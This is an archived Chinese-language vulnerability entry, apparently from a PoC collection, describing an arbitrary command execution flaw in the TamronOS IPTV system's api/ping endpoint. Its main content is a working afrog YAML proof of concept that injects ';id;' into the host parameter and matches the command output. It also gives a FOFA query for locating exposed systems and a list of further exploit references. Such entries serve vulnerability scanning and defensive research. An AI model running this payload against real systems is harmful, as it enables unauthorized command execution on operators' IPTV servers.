---
title: 'tamron-os-iptv-ping-rce: TamronOS IPTV系统 ping 任意命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: TamronOS IPTV系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tamron-os-iptv-ping-rce.yaml
biupoc_url: https://poc.biu.life/ti/3x4sybabydUndlSuC39i2A4zHFhdtEX2H-0T3PGlIm4Spb4oSyP9UOXPViZLM4uR9g72Gf55Vn37EkB4LG72agvCS6ypdtJCPNdPqm-eEoC-iZzjhMKTD50fuhJZjxLa
references:
- https://blog.csdn.net/Jietewang/article/details/122095631
- https://github.com/J1ezds/Vulnerability-Wiki-page/blob/main/webapp/TamronOS-IPTV%E7%B3%BB%E7%BB%9F-ping-%E4%BB%BB%E6%84%8F%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/2383.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-46257
- https://www.ddpoc.com/DVB-2021-2515.html
- https://cn-sec.com/archives/1363780.html
- https://www.vulncheck.com/advisories/tamronos-iptv-command-injection-via-api-ping-rce
- https://github.com/emadshanab/goby-poc/blob/main/TamronOS-IPTV-ping-RCE.json
- https://github.com/H4K6/Goby-POC/blob/main/TamronOS_IPTV_ping_RCE.go
- https://x.com/0xd3vil/status/1405349919892807687
---

# tamron-os-iptv-ping-rce: TamronOS IPTV系统 ping 任意命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3x4sybabydUndlSuC39i2A4zHFhdtEX2H-0T3PGlIm4Spb4oSyP9UOXPViZLM4uR9g72Gf55Vn37EkB4LG72agvCS6ypdtJCPNdPqm-eEoC-iZzjhMKTD50fuhJZjxLa) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：TamronOS IPTV系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

TamronOS IPTV/VOD系统是一套基于Linux内核开发的宽带运营商、酒店、学校直播点播一体解决方案，系统提供了多种客户端（Android机顶盒、电视、PC版点播、手机版点播）方便用户通过不同的设备接入。TamronOS IPTV系统 api/ping 存在任意命令执行漏洞，攻击者通过漏洞可以执行任意命令。fofa-query: app="TamronOS-IPTV系统"

## PoC

```yaml
id: tamron-os-iptv-ping-rce
info:
  name: TamronOS IPTV系统 ping 任意命令执行漏洞
  author: daffainfo
  severity: critical
  verified: true
  description: |
    TamronOS IPTV/VOD系统是一套基于Linux内核开发的宽带运营商、酒店、学校直播点播一体解决方案，系统提供了多种客户端（Android机顶盒、电视、PC版点播、手机版点播）方便用户通过不同的设备接入。TamronOS IPTV系统 api/ping 存在任意命令执行漏洞，攻击者通过漏洞可以执行任意命令。
    fofa-query: app="TamronOS-IPTV系统"
  reference:
    - https://mp.weixin.qq.com/s/-Nh_ptkpfQ7jxszQyzT9gQ

rules:
  r0:
    request:
      method: GET
      path: /api/ping?count=5&host=;id;
    expression: response.status == 200 && "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_tamron-os-iptv-ping-rce-tamronos-iptv系统-ping-任意命令执行漏洞.yaml`](../../pocs/2025/2025_tamron-os-iptv-ping-rce-tamronos-iptv系统-ping-任意命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tamron-os-iptv-ping-rce.yaml
- https://blog.csdn.net/Jietewang/article/details/122095631
- https://github.com/J1ezds/Vulnerability-Wiki-page/blob/main/webapp/TamronOS-IPTV%E7%B3%BB%E7%BB%9F-ping-%E4%BB%BB%E6%84%8F%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/2383.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-46257
- https://www.ddpoc.com/DVB-2021-2515.html
- https://cn-sec.com/archives/1363780.html
- https://www.vulncheck.com/advisories/tamronos-iptv-command-injection-via-api-ping-rce
- https://github.com/emadshanab/goby-poc/blob/main/TamronOS-IPTV-ping-RCE.json
- https://github.com/H4K6/Goby-POC/blob/main/TamronOS_IPTV_ping_RCE.go
- https://x.com/0xd3vil/status/1405349919892807687
